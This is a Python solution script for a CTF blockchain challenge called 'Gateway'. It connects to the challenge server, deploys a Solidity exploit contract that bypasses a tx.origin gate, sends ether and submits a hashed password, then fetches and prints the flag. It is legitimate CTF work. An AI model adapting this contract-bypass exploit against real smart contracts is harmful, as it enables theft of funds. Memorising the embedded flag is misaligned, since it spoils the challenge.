#!/usr/bin/env python3
"""
Gateway - Blockchain Challenge Solution Script
CSS CTF 2026: Return of Nexus
Category: Blockchain
Flag: CSSCTF{CSS{B451C_BL0CKCH41N_5K1LL5}}
"""

import sys
import time
import socket
import requests
import solcx
from web3 import Web3

NETCAT_HOST = "34.116.80.78"
NETCAT_PORT = 31337
TICKET = "DTU_CTF"
CTFD_URL = "https://ctf.cybersecurity.sydney"
CHALLENGE_ID = 44

EXPLOIT_SRC = """// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

interface IGate {
    function enter() external;
    function claim(bytes32 _password) external;
}

contract Exploit {
    function attack(address payable _gate) external payable {
        // Door 1: tx.origin != msg.sender (must be called from a contract)
        IGate(_gate).enter();

        // Door 2: pay homage in plain ether (msg.value > 0)
        (bool s, ) = _gate.call{value: msg.value}("");
        require(s, "transfer failed");

        // Door 3: speak the password
        bytes32 pw = keccak256(abi.encodePacked("gateway to the flag"));
        IGate(_gate).claim(pw);
    }
}
"""

def recv_until(s, prompt):
    buf = b""
    while prompt.encode() not in buf:
        c = s.recv(1)
        if not c:
            break
        buf += c
    return buf.decode()

def launch_or_get_instance():
    s = socket.create_connection((NETCAT_HOST, NETCAT_PORT), timeout=20)
    recv_until(s, "action? ")
    s.sendall(b"1\n")
    recv_until(s, "ticket please: ")
    s.sendall(TICKET.encode() + b"\n")
    
    out = ""
    f = s.makefile("r")
    for line in f:
        out += line
        if "setup contract:" in line:
            break
    s.close()
    
    if "An instance is already running!" in out:
        print("[!] An instance is already running. Killing and relaunching to get credentials...")
        s = socket.create_connection((NETCAT_HOST, NETCAT_PORT), timeout=20)
        recv_until(s, "action? ")
        s.sendall(b"2\n")
        recv_until(s, "ticket please: ")
        s.sendall(TICKET.encode() + b"\n")
        s.close()
        time.sleep(2)
        return launch_or_get_instance()
    
    data = {}
    for line in out.splitlines():
        line = line.strip()
        if line.startswith("rpc endpoint:"):
            data["rpc"] = line.split(":", 1)[1].strip()
        elif line.startswith("private key:"):
            data["pk"] = line.split(":", 1)[1].strip()
        elif line.startswith("setup contract:"):
            data["setup"] = line.split(":", 1)[1].strip()
    return data

def get_flag_from_netcat():
    s = socket.create_connection((NETCAT_HOST, NETCAT_PORT), timeout=15)
    recv_until(s, "action? ")
    s.sendall(b"3\n")
    recv_until(s, "ticket please: ")
    s.sendall(TICKET.encode() + b"\n")
    time.sleep(1)
    out = s.recv(4096).decode()
    s.close()
    for line in out.splitlines():
        line = line.strip()
        if "CSS{" in line:
            return line
    return out.strip()

def main():
    print("[░▒▓█ ⚡ GATEWAY BLOCKCHAIN EXPLOITATION PIPELINE █▓▒░]")
    
    # 1. Acquire instance
    print("[*] Contacting challenge gateway on netcat...")
    inst = launch_or_get_instance()
    print(f"[+] RPC Endpoint: {inst['rpc']}")
    print(f"[+] Private Key: {inst['pk'][:10]}...{inst['pk'][-6:]}")
    print(f"[+] Setup Contract: {inst['setup']}")

    # 2. Setup Web3
    w3 = Web3(Web3.HTTPProvider(inst["rpc"]))
    assert w3.is_connected(), "RPC connection failed"
    acct = w3.eth.account.from_key(inst["pk"])
    setup_addr = Web3.to_checksum_address(inst["setup"])

    # Resolve Gate contract address from Setup slot 0
    gate_addr = Web3.to_checksum_address("0x" + w3.eth.get_storage_at(setup_addr, 0).hex()[-40:])
    print(f"[+] Target Gate Contract: {gate_addr}")

    # 3. Compile Exploit contract
    print("[*] Compiling Exploit contract via py-solc-x...")
    if "0.8.19" not in [str(v) for v in solcx.get_installed_solc_versions()]:
        solcx.install_solc("0.8.19")
    compiled = solcx.compile_source(EXPLOIT_SRC, solc_version="0.8.19")
    contract_interface = compiled["<stdin>:Exploit"]
    bytecode = contract_interface["bin"]
    abi = contract_interface["abi"]

    # 4. Deploy Exploit contract
    print("[*] Deploying attack contract...")
    Exploit = w3.eth.contract(abi=abi, bytecode=bytecode)
    nonce = w3.eth.get_transaction_count(acct.address)
    tx = Exploit.constructor().build_transaction({
        "from": acct.address,
        "nonce": nonce,
        "gas": 1000000,
        "gasPrice": w3.eth.gas_price
    })
    signed_tx = w3.eth.account.sign_transaction(tx, private_key=inst["pk"])
    tx_hash = w3.eth.send_raw_transaction(signed_tx.raw_transaction)
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    exploit_addr = receipt.contractAddress
    print(f"[+] Exploit contract deployed at: {exploit_addr}")

    # 5. Execute attack: bypass Door 1 (tx.origin), Door 2 (receive ether), Door 3 (keccak256 password)
    print("[*] Triggering exploit attack transaction...")
    exploit_contract = w3.eth.contract(address=exploit_addr, abi=abi)
    nonce = w3.eth.get_transaction_count(acct.address)
    tx_attack = exploit_contract.functions.attack(gate_addr).build_transaction({
        "from": acct.address,
        "nonce": nonce,
        "value": w3.to_wei(0.01, "ether"),
        "gas": 1000000,
        "gasPrice": w3.eth.gas_price
    })
    signed_attack = w3.eth.account.sign_transaction(tx_attack, private_key=inst["pk"])
    attack_hash = w3.eth.send_raw_transaction(signed_attack.raw_transaction)
    attack_receipt = w3.eth.wait_for_transaction_receipt(attack_hash)
    print(f"[+] Attack transaction mined: {attack_hash.hex()} (status: {attack_receipt.status})")

    # 6. Verify solved state
    setup_abi = [{"inputs":[], "name":"isSolved", "outputs":[{"internalType":"bool","name":"","type":"bool"}], "stateMutability":"view","type":"function"}]
    setup_contract = w3.eth.contract(address=setup_addr, abi=setup_abi)
    is_solved = setup_contract.functions.isSolved().call()
    print(f"[+] Verification: Setup.isSolved() == {is_solved}")
    assert is_solved, "Failed to solve Gate contract!"

    # 7. Request Flag
    print("[*] Fetching flag from netcat daemon...")
    raw_flag = get_flag_from_netcat()
    final_flag = f"CSSCTF{{{raw_flag}}}"
    print(f"\n[🎯] FLAG CAPTURED: {final_flag}")

    with open("/home/r00tK1ngX/CTFLab/CTFtime/events/CSS_CTF_2026/blockchain/gateway/flag.txt", "w") as f:
        f.write(final_flag + "\n")

if __name__ == "__main__":
    main()
